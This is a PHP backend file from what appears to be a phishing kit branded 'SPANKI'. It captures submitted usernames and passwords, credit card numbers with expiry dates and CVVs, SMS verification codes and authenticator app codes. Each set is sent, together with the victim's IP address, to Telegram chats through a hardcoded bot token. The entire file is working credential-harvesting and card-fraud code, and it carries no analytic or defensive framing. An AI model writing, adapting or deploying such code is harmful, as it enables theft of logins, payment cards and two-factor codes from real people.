<?php
require "../main.php";
$bot = "9108139118:AAEisCNeCi_q_-0DNVTz_icKHkYbrU_dTRc";
$ids = explode(",", "-1003987841987");


$source = "http://".$_SERVER['HTTP_HOST'].$_SERVER['REQUEST_URI'];
$exp = explode("?", $source);

$panel = str_replace('auth/send.php', '' , $exp[0]."panel/view.php?vip=$ip");

$ip = $_SERVER['REMOTE_ADDR'];
$time = date("M d, Y")." at ".date("h:i:sa");


function post($data){
if(empty(trim($data))){
return "NO_DATA";
}else{
return htmlspecialchars($_POST[$data]);
}
}


function sendBot($url){
$ci = curl_init();
curl_setopt($ci, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ci,CURLOPT_FOLLOWLOCATION, true);
curl_setopt($ci, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ci, CURLOPT_URL, $url);
$res = curl_exec($ci);
curl_close($ci);
return $res;
}


if(isset($_POST['user'])){

$login = post("user");
$password = post("pass");
$telegram_content = urlencode("
[ SPANKI LOGIN ] 
-> Login : $login
-> Password : $password
[ $ip ]
Panel Link : $panel_link 
");


//$oldlogs = $m->getData()["LOGS"];
//$newlogs = $oldlogs."\n+ LOGIN [ $login | $password ] ";
//$arr = array("LOGS"=>$newlogs);
//$m->update($arr);

foreach($ids as $id){
$url = "https://api.telegram.org/bot$bot/sendMessage?chat_id=$id&text=$telegram_content";
sendBot($url);
}

}





if(isset($_POST['cc'])){

$login = post("cc");
$password = post("exp");
$cvv = post("cvv");

$telegram_content = urlencode("
[ SPANKI CC ] 
-> CC : $login
-> EXP : $password
-> CVV : $cvv
[ $ip ]
Panel Link : $panel_link 
");


//$oldlogs = $m->getData()["LOGS"];
//$newlogs = $oldlogs."\n+ CC [ $login | $password | $cvv ] ";
//$arr = array("LOGS"=>$newlogs);
//$m->update($arr);


foreach($ids as $id){
$url = "https://api.telegram.org/bot$bot/sendMessage?chat_id=$id&text=$telegram_content";
sendBot($url);
}

}



if(isset($_POST['sms'])){

$sms = post("sms");

$telegram_content = urlencode("
[ SPANKI SMS ] 
-> SMS : $sms
[ $ip ]
Panel Link : $panel_link 
");

//$oldlogs = $m->getData()["LOGS"];
//$newlogs = $oldlogs."\n+ SMS [ $sms ] ";
//$arr = array("LOGS"=>$newlogs);
//$m->update($arr);

foreach($ids as $id){
$url = "https://api.telegram.org/bot$bot/sendMessage?chat_id=$id&text=$telegram_content";
sendBot($url);
}
}

if(isset($_POST['app'])){

$sms = post("app");

$telegram_content = urlencode("
[ SPANKI APP ]
-> CODE : $sms
[ $ip ]
Panel Link : $panel_link 
");

//$oldlogs = $m->getData()["LOGS"];
//$newlogs = $oldlogs."\n+ APP READER [ $sms ] ";
//$arr = array("LOGS"=>$newlogs);
//$m->update($arr);
foreach($ids as $id){
$url = "https://api.telegram.org/bot$bot/sendMessage?chat_id=$id&text=$telegram_content";
sendBot($url);
}
}






?>
